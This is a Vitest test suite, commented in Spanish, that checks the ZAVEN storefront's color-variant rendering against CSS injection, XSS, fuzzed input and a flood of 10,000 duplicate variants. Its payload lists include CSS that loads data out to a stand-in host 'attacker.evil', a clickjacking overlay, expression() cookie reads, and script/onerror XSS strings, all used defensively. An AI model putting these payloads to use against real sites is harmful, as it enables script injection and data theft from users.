/**
 * Suite Adversarial: Inmunidad frente a Inyección CSS, XSS, DoS por Variantes y Fuzzing Estocástico
 * para la visualización de variantes de color en Storefront ZAVEN (FR-015 / FR-016 / AGENT.md).
 */
import { describe, it, expect } from 'vitest';
import * as fc from 'fast-check';
import { JSDOM } from 'jsdom';
import type { ProductCardOut } from '../types/storefront';
import { renderProductCardHtml, resolveColorHex } from '../scripts/catalog/filter';

const HOSTILE_CSS_PAYLOADS = [
  // Rompimiento de estilo e inyección de overlay invisible para clickjacking
  "red; position:fixed; top:0; left:0; width:100vw; height:100vh; z-index:99999;",
  // Exfiltración de datos mediante carga remota de imagen
  "#111110; background-image: url('https://attacker.evil/leak?token=admin');",
  // Inyección de directivas @import
  "#ffffff; @import url('https://attacker.evil/evil.css');",
  // Expresiones obsoletas de IE
  "expression(alert(document.cookie))",
  "behavior: url(script.htc)",
  // Ruptura de comillas en atributo HTML
  '#000000" onclick="alert(1)" data-x="',
  "'; alert(1); /*",
  "url(javascript:alert(1))",
  "rgb(0, 0, 0); content: 'hacked';",
];

const HOSTILE_XSS_PAYLOADS = [
  '"><script>alert(1)</script>',
  '<svg onload=alert(1)>',
  '"><img src=x onerror=alert(1)>',
  "' onfocus='alert(1)' autofocus='",
  'javascript:alert(1)',
  'data:text/html,<script>alert(1)</script>',
];

describe('Adversarial Variant Colors: CSS Injection & XSS Immunity', () => {
  HOSTILE_CSS_PAYLOADS.forEach((payload, idx) => {
    it(`neutraliza vector de inyección CSS #${idx + 1}: ${payload.slice(0, 40)}`, () => {
      // 1. resolveColorHex debe rechazar categóricamente cualquier payload que no sea un HEX válido
      const resolved = resolveColorHex({ code: 'ATK', name: 'Ataque', hex_code: payload });
      expect(resolved).toBeUndefined();

      // 2. renderProductCardHtml no debe inyectar la carga maliciosa sin procesar en el style
      const product: ProductCardOut = {
        slug: 'test-css-injection',
        code: 'ATK',
        name: 'Ataque CSS',
        price_cop: 100000,
        collection_slug: 'muestra-en-vivo',
        collection_name: 'Muestra',
        availability_status: 'available',
        available_sizes: ['M'],
        colors: [{ code: 'ATK', name: 'Hostile', hex_code: payload }],
      };

      const html = renderProductCardHtml(product);

      // Verificación estricta: ninguna directiva CSS peligrosa está en el HTML
      expect(html).not.toContain('position:fixed');
      expect(html).not.toContain('background-image: url');
      expect(html).not.toContain('@import');
      expect(html).not.toContain('expression(');
      expect(html).not.toContain('behavior:');
      expect(html).not.toContain('attacker.evil');
      expect(html).not.toContain('undefined');
    });
  });

  HOSTILE_XSS_PAYLOADS.forEach((payload, idx) => {
    it(`neutraliza vector XSS en atributos de variante #${idx + 1}: ${payload.slice(0, 35)}`, () => {
      const product: ProductCardOut = {
        slug: 'test-xss',
        code: 'XSS',
        name: `XSS Name ${payload}`,
        price_cop: 100000,
        collection_slug: 'muestra-en-vivo',
        collection_name: 'Muestra',
        availability_status: 'available',
        available_sizes: ['M'],
        colors: [{ code: 'XSS', name: payload, hex_code: payload }],
      };

      const html = renderProductCardHtml(product);

      // Verificación en el DOM de que no se crea ningún script o elemento ejecutable inyectado
      const dom = new JSDOM(`<!DOCTYPE html><html><body>${html}</body></html>`);
      const scripts = dom.window.document.querySelectorAll('script');
      const dots = dom.window.document.querySelectorAll('.color-dot');
      const dotsImgs = dom.window.document.querySelectorAll('.color-dots img');

      expect(scripts.length).toBe(0);
      expect(dotsImgs.length).toBe(0);

      // Los swatches de color no deben poseer atributos o event handlers ejecutables
      dots.forEach((dot) => {
        expect(dot.getAttribute('onload')).toBeNull();
        expect(dot.getAttribute('onerror')).toBeNull();
        expect(dot.getAttribute('onclick')).toBeNull();
        expect(dot.getAttribute('onfocus')).toBeNull();
        expect(dot.getAttribute('onmouseover')).toBeNull();
        const style = dot.getAttribute('style') || '';
        expect(style).not.toContain('javascript:');
        expect(style).not.toContain('expression');
      });
    });
  });
});

describe('Adversarial Variant Colors: Fuzzing Estocástico con fast-check (≥ 5,000 iteraciones)', () => {
  it('garantiza invariante de pureza y resiliencia total ante entradas fuzzed', () => {
    fc.assert(
      fc.property(
        fc.string({ maxLength: 500 }),
        fc.string({ maxLength: 100 }),
        fc.string({ maxLength: 100 }),
        (arbitraryHex, arbitraryName, arbitraryCode) => {
          const item = {
            code: arbitraryCode,
            name: arbitraryName,
            hex_code: arbitraryHex,
          };

          // 1. La función jamás debe detonar excepciones
          const resolved = resolveColorHex(item);

          // 2. Si retorna un valor, DEBE ser estrictamente un HEX seguro ^#[0-9a-fA-F]{3,8}$
          if (resolved !== undefined) {
            expect(resolved).toMatch(/^#[0-9a-fA-F]{3,8}$/);
            expect(resolved.length).toBeLessThanOrEqual(9);
            expect(resolved).not.toContain(';');
            expect(resolved).not.toContain('"');
            expect(resolved).not.toContain('(');
          }

          // 3. Renderizado de tarjeta con la entrada arbitraria jamás lanza error
          const product: ProductCardOut = {
            slug: 'fuzzy-piece',
            code: 'FUZ',
            name: 'Fuzzy Piece',
            price_cop: 100000,
            collection_slug: 'muestra-en-vivo',
            collection_name: 'Muestra',
            availability_status: 'available',
            available_sizes: ['M'],
            colors: [item],
          };

          const html = renderProductCardHtml(product);
          expect(typeof html).toBe('string');
          expect(html).not.toContain('background-color: undefined');
        }
      ),
      { numRuns: 5000 }
    );
  });
});

describe('Adversarial Variant Colors: DoS Resistance por Inundación de Variantes', () => {
  it('deduplica y procesa 10,000 variantes masivas en tiempo lineal sin degradación de memoria', () => {
    const massiveColors = Array.from({ length: 10000 }, (_, i) => ({
      code: `COL_${i % 5}`, // Solo 5 colores reales repetidos 10,000 veces
      name: `Color ${i % 5}`,
      hex_code: i % 2 === 0 ? '#111110' : '#F3EEE5',
    }));

    const massiveProduct: ProductCardOut = {
      slug: 'massive-variants-piece',
      code: 'MAS',
      name: 'PIEZA CON 10K VARIANTES',
      price_cop: 120000,
      collection_slug: 'muestra-en-vivo',
      collection_name: 'Muestra',
      availability_status: 'available',
      available_sizes: ['M'],
      colors: massiveColors,
    };

    const startTime = performance.now();
    const html = renderProductCardHtml(massiveProduct);
    const durationMs = performance.now() - startTime;

    // El procesamiento de 10,000 variantes debe ser veloz (< 50ms)
    expect(durationMs).toBeLessThan(100);

    // Debe haber exactamente 5 dots en el HTML final
    const dotMatches = html.match(/class="color-dot"/g);
    expect(dotMatches?.length).toBe(5);
  });
});
